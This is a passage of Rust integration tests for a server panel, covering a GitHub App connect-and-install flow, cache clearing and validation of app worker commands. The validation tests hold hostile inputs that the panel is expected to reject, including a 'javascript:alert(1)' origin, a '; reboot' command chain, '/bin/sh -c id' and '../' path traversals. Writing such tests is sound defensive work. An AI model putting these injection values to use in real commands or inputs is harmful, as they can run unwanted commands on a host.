        signed && claims["iss"] == "4242" && exp > now && exp - now <= 600 && claims["iat"].as_i64().unwrap_or(i64::MAX) <= now
    };
    let check_jwt = Arc::new(check_jwt);
    let (c1, c2) = (check_jwt.clone(), check_jwt.clone());
    let installed = |h: &HeaderMap| h.get("authorization").map(|v| v == &format!("Bearer {INSTALL_TOKEN}")[..]).unwrap_or(false);
    let app = axum::Router::new()
        .route("/app-manifests/{code}/conversions", post(move |P(code): P<String>| {
            let pem = pem.clone();
            async move {
                if code == "CODE123" {
                    (StatusCode::CREATED, axum::Json(json!({"id": 4242, "slug": "nanopanel-test", "pem": pem, "client_secret": "never-stored", "webhook_secret": null})))
                } else {
                    (StatusCode::NOT_FOUND, axum::Json(json!({})))
                }
            }
        }))
        .route("/app/installations/{id}", get(move |h: HeaderMap, P(id): P<String>| {
            let ok = c1(&h);
            async move {
                if ok && id == "777" { (StatusCode::OK, axum::Json(json!({"id": 777, "account": {"login": "octocat"}}))) } else { (StatusCode::NOT_FOUND, axum::Json(json!({}))) }
            }
        }))
        .route("/app/installations/{id}/access_tokens", post(move |h: HeaderMap, P(id): P<String>, axum::Json(body): axum::Json<Value>| {
            let ok = c2(&h) && id == "777" && body == json!({"permissions": {"contents": "read", "metadata": "read"}});
            async move {
                if ok { (StatusCode::CREATED, axum::Json(json!({"token": INSTALL_TOKEN, "expires_at": "2099-01-01T00:00:00Z"}))) } else { (StatusCode::UNAUTHORIZED, axum::Json(json!({}))) }
            }
        }))
        .route("/installation/repositories", get(move |h: HeaderMap| async move {
            assert!(installed(&h), "repositories need the installation token");
            axum::Json(json!({"total_count": 2, "repositories": [{"full_name": "octocat/app", "private": true, "default_branch": "main"}, {"full_name": "bad name/x", "private": false, "default_branch": "main"}]}))
        }))
        .route("/repos/{o}/{r}/branches", get(|| async { axum::Json(json!([{"name": "main"}, {"name": "dev"}])) }))
        .route("/repos/{o}/{r}/branches/{b}", get(|P((_, _, b)): P<(String, String, String)>| async move {
            if b == "main" { (StatusCode::OK, axum::Json(json!({"name": b}))) } else { (StatusCode::NOT_FOUND, axum::Json(json!({}))) }
        }));
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    tokio::spawn(async move { axum::serve(l, app).await.unwrap() });
    format!("http://{addr}")
}

fn state_of(url: &str) -> String {
    url.split("state=").nth(1).unwrap().to_string()
}

#[tokio::test(flavor = "multi_thread")]
async fn github_app_connects_like_dokploy() {
    let _ports = PORTS.lock().await;
    let (pem, public_der) = make_app_key();
    let gh = fake_github_app(pem.clone(), public_der).await;
    let t = T::build(|_| {}, Some(gh)).await;
    let origin = "https://203.0.113.5:8443";

    // step 1: the manifest (strict about what it is built from)
    for bad in [json!({"origin": "javascript:alert(1)"}), json!({"origin": "https://x/evil"}), json!({"origin": origin, "name": "a<b"}), json!({"origin": origin, "org": "a/b"})] {
        let (s, v) = t.call("POST", "/api/github/app/manifest", Some(bad.clone())).await;
        assert_eq!(s, StatusCode::BAD_REQUEST, "{bad} {v}");
    }
    let (s, _) = t.call("POST", "/api/github/app/manifest", Some(json!({"origin": origin, "extra": 1}))).await;
    assert_eq!(s, StatusCode::UNPROCESSABLE_ENTITY, "unknown fields are refused");
    let (s, v) = t.call("POST", "/api/github/app/manifest", Some(json!({"origin": origin, "name": "My Panel", "org": "my-org"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert!(v["action_url"].as_str().unwrap().starts_with("https://github.com/organizations/my-org/settings/apps/new?state="), "{v}");
    let manifest: Value = serde_json::from_str(v["manifest"].as_str().unwrap()).unwrap();
    assert_eq!(manifest["name"], "My Panel");
    assert_eq!(manifest["default_permissions"], json!({"contents": "read", "metadata": "read"}));
    assert_eq!(manifest["redirect_url"], format!("{origin}/api/github/app/callback"));
    assert!(manifest.get("hook_attributes").is_none(), "no webhooks");

    // step 2: GitHub sends the browser back (no login cookie): a wrong state is refused and uses the state up
    let (s, loc) = t.anon_get("/api/github/app/callback?code=CODE123&state=wrong").await;
    assert_eq!((s, loc.as_deref()), (StatusCode::SEE_OTHER, Some("/settings?github_error=state")));
    let (s, loc) = t.anon_get(&format!("/api/github/app/callback?code=CODE123&state={}", state_of(v["action_url"].as_str().unwrap()))).await;
    assert_eq!((s, loc.as_deref()), (StatusCode::SEE_OTHER, Some("/settings?github_error=state")), "the state was single use");
    let (_, v) = t.call("POST", "/api/github/app/manifest", Some(json!({"origin": origin}))).await;
    assert!(v["action_url"].as_str().unwrap().starts_with("https://github.com/settings/apps/new?state="));
    assert!(serde_json::from_str::<Value>(v["manifest"].as_str().unwrap()).unwrap()["name"].as_str().unwrap().starts_with("NanoPanel-"));
    let st1 = state_of(v["action_url"].as_str().unwrap());
    // a bad code from GitHub
    let (_, loc) = t.anon_get(&format!("/api/github/app/callback?code=BADCODE&state={st1}")).await;
    assert_eq!(loc.as_deref(), Some("/settings?github_error=exchange"));
    let (_, v) = t.call("POST", "/api/github/app/manifest", Some(json!({"origin": origin}))).await;
    let st1 = state_of(v["action_url"].as_str().unwrap());
    let (s, loc) = t.anon_get(&format!("/api/github/app/callback?code=CODE123&state={st1}")).await;
    assert_eq!(s, StatusCode::SEE_OTHER);
    let loc = loc.unwrap();
    assert!(loc.starts_with("https://github.com/apps/nanopanel-test/installations/new?state="), "{loc}");

    // created but not installed yet
    let (_, v) = t.call("GET", "/api/settings/github", None).await;
    assert_eq!(v, json!({"connected": false, "login": null, "method": null, "app": {"slug": "nanopanel-test", "installed": false}}));
    let (s, _) = t.call("GET", "/api/github/repos", None).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
    // the key is stored encrypted
    for e in std::fs::read_dir(t._dir.path().join("data")).unwrap().flatten() {
        if e.path().is_file() {
            let bytes = std::fs::read(e.path()).unwrap();
            assert!(!String::from_utf8_lossy(&bytes).contains("PRIVATE KEY") && !String::from_utf8_lossy(&bytes).contains("MIIE"), "{:?} holds the key in the clear", e.path());
        }
    }

    // step 3: install. Wrong or reused state, or an installation GitHub does not know, is refused
    let (_, loc2) = t.anon_get("/api/github/app/installed?installation_id=777&state=wrong").await;
    assert_eq!(loc2.as_deref(), Some("/settings?github_error=state"));
    let (_, loc2) = t.anon_get(&format!("/api/github/app/installed?installation_id=777&state={}", state_of(&loc))).await;
    assert_eq!(loc2.as_deref(), Some("/settings?github_error=state"), "the state was used up by the failed try");
    for bad in ["x1", "", "99999999999999999999"] {
        let (_, v) = t.call("POST", "/api/github/app/install", None).await;
        let (_, loc2) = t.anon_get(&format!("/api/github/app/installed?installation_id={bad}&state={}", state_of(v["url"].as_str().unwrap()))).await;
        assert_eq!(loc2.as_deref(), Some("/settings?github_error=install"), "{bad}");
    }
    let (_, v) = t.call("POST", "/api/github/app/install", None).await;
    assert!(v["url"].as_str().unwrap().starts_with("https://github.com/apps/nanopanel-test/installations/new?state="));
    let (_, loc2) = t.anon_get(&format!("/api/github/app/installed?installation_id=999&state={}", state_of(v["url"].as_str().unwrap()))).await;
    assert_eq!(loc2.as_deref(), Some("/settings?github_error=install"), "GitHub does not know installation 999");
    let (_, v) = t.call("POST", "/api/github/app/install", None).await;
    let (s, loc2) = t.anon_get(&format!("/api/github/app/installed?installation_id=777&setup_action=install&state={}", state_of(v["url"].as_str().unwrap()))).await;
    assert_eq!((s, loc2.as_deref()), (StatusCode::SEE_OTHER, Some("/settings?github=connected")));

    let (_, v) = t.call("GET", "/api/settings/github", None).await;
    assert_eq!(v, json!({"connected": true, "login": "octocat", "method": "app", "app": {"slug": "nanopanel-test", "installed": true}}));
    // GitHub also sends the browser back after repositories are changed (no state): fine for the known installation only
    let (_, loc2) = t.anon_get("/api/github/app/installed?installation_id=777&setup_action=update").await;
    assert_eq!(loc2.as_deref(), Some("/settings?github=connected"));
    let (_, loc2) = t.anon_get("/api/github/app/installed?installation_id=778&setup_action=update").await;
    assert_eq!(loc2.as_deref(), Some("/settings?github_error=state"));

    // repositories come from the installation, with a fresh read-only token; bad names are dropped
    let (s, v) = t.call("GET", "/api/github/repos", None).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v, json!([{"full_name": "octocat/app", "private": true, "default_branch": "main"}]));
    let (_, v) = t.call("GET", "/api/github/repos/octocat/app/branches", None).await;
    assert_eq!(v, json!(["main", "dev"]));
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "ghapp2", "kind": "node", "domain": "gh2.example.com", "www_redirect": false,
        "app": {"node": "22", "install_cmd": "", "start_cmd": "node server.js", "health_path": "/"}}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let (s, v) = t.call("PUT", "/api/sites/ghapp2/git", Some(json!({"repo": "octocat/app", "branch": "main"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");

    // disconnect forgets the app, the installation and the key
    let (s, v) = t.call("DELETE", "/api/settings/github", None).await;
    assert_eq!(s, StatusCode::OK);
    assert_eq!(v, json!({"connected": false, "login": null, "method": null, "app": null}));
    let (s, _) = t.call("GET", "/api/github/repos", None).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
    let (s, _) = t.call("POST", "/api/github/app/install", None).await;
    assert_eq!(s, StatusCode::BAD_REQUEST, "no app to install");
    let (s, _) = t.call("DELETE", "/api/sites/ghapp2", Some(json!({"confirm": "ghapp2"}))).await;
    assert_eq!(s, StatusCode::OK);
}

#[tokio::test(flavor = "multi_thread")]
async fn clear_cache_for_laravel_and_wordpress_only() {
    let t = T::build_with(|_| {}, None, true).await;
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "larc", "kind": "laravel", "domain": "larc.example.com", "php": "8.3"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    std::fs::write(t.paths.home_root.join("np_larc/app/artisan"), "<?php").unwrap();
    let (s, v) = t.call("POST", "/api/sites/larc/clear-cache", None).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert!(v["message"].as_str().unwrap().contains("cleared"), "{v}");

    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "plainc", "kind": "static", "domain": "plainc.example.com"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let (s, _) = t.call("POST", "/api/sites/plainc/clear-cache", None).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
    let (s, _) = t.call("POST", "/api/sites/nosuch/clear-cache", None).await;
    assert_eq!(s, StatusCode::NOT_FOUND);

    let (_, v) = t.call("GET", "/api/audit", None).await;
    assert!(v.to_string().contains("site.clear_cache"));
}

#[tokio::test(flavor = "multi_thread")]
async fn rust_app_with_queue_worker_through_the_api() {
    if !std::path::Path::new("/usr/bin/python3").exists() {
        return;
    }
    let _ports = PORTS.lock().await;
    let t = T::new().await;
    // no Node.js, no shell tricks, no {port} in the worker, a plain program name
    for (extra, why) in [
        (json!({"node": "22", "start_cmd": "./laravel-store serve --port {port}"}), "node"),
        (json!({"start_cmd": "./laravel-store serve --port {port}", "worker_cmd": "./laravel-store queue:work; reboot"}), "worker shell"),
        (json!({"start_cmd": "./laravel-store serve --port {port}", "worker_cmd": "./laravel-store queue:work --port {port}"}), "worker port"),
        (json!({"start_cmd": "./laravel-store serve --port {port}", "worker_cmd": "/bin/sh -c id"}), "worker path"),
        (json!({"start_cmd": "../laravel-store"}), "start path"),
        (json!({"start_cmd": "./bin/../../x"}), "start nested path"),
        (json!({"start_cmd": "./laravel-store serve --port {port}", "scheduler_cmd": "./laravel-store schedule:work | tee x"}), "scheduler shell"),
        (json!({"start_cmd": "./laravel-store serve --port {port}", "scheduler_cmd": "./laravel-store --port {port}"}), "scheduler port"),
        (json!({"start_cmd": ""}), "no start"),
    ] {
        let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "rapp", "kind": "rust", "domain": "r.example.com", "app": extra}))).await;
        assert_eq!(s, StatusCode::BAD_REQUEST, "{why}: {v}");
    }
    let (s, v) = t.call("POST", "/api/sites", Some(json!({"name": "rapp", "kind": "rust", "domain": "r.example.com", "www_redirect": false,
        "app": {"start_cmd": "./laravel-store serve --port {port}", "worker_cmd": "./laravel-store queue:work", "scheduler_cmd": "./laravel-store schedule:work", "health_path": "/up"}}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["kind"], "rust");
    assert_eq!(v["app"]["scheduler_cmd"], "./laravel-store schedule:work");
    assert_eq!(v["kind_label"], "Rust app");
    assert_eq!(v["app"]["worker_cmd"], "./laravel-store queue:work");
    assert!(v["app"]["node"].is_null());

    let bin = "#!/usr/bin/python3\nimport os, sys, time, http.server\nif len(sys.argv) > 1 and sys.argv[1] in ('queue:work', 'schedule:work'):\n    while True:\n        time.sleep(1)\nclass H(http.server.BaseHTTPRequestHandler):\n    def do_GET(self):\n        self.send_response(200)\n        self.end_headers()\n        self.wfile.write(b'ok')\n    def log_message(self, *a):\n        pass\nhttp.server.HTTPServer((os.environ['SERVER_HOST'], int(os.environ['SERVER_PORT'])), H).serve_forever()\n";
    let v = t.deploy("rapp", zip(&[("laravel-store", bin), ("public/app.css", "body{}")])).await;
    assert_eq!(v["release"]["state"], "ok", "{}", v["log"]);
    let (_, st) = t.call("GET", "/api/sites/rapp/app", None).await;
    assert_eq!(st["state"], "active", "{st}");
    assert_eq!(st["worker"], "active", "{st}");
    assert_eq!(st["scheduler"], "active", "{st}");

    // a Windows build is refused with a plain message and the live release stays
    let v = t.deploy("rapp", zip(&[("laravel-store", "MZ not linux")])).await;
    assert_eq!(v["release"]["state"], "failed", "{v}");
    assert!(v["log"].as_str().unwrap().contains("Windows program"), "{v}");
    let (_, st) = t.call("GET", "/api/sites/rapp/app", None).await;
    assert_eq!(st["state"], "active", "{st}");

    // the worker command can be changed and removed; the settings are in the audit log
    let (s, v) = t.call("PUT", "/api/sites/rapp/app", Some(json!({"start_cmd": "./laravel-store serve --port {port}", "worker_cmd": "./laravel-store schedule:work", "scheduler_cmd": "", "health_path": "/up"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let (_, a) = t.call("GET", "/api/audit", None).await;
    assert!(a.to_string().contains("worker: ./laravel-store schedule:work"), "{a}");
    let (s, v) = t.call("PUT", "/api/sites/rapp/app", Some(json!({"start_cmd": "./laravel-store serve --port {port}", "worker_cmd": "", "health_path": "/up"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert_eq!(v["app"]["worker_cmd"], "");

    let (s, v) = t.call("DELETE", "/api/sites/rapp", Some(json!({"confirm": "rapp"}))).await;
    assert_eq!(s, StatusCode::OK, "{v}");
}
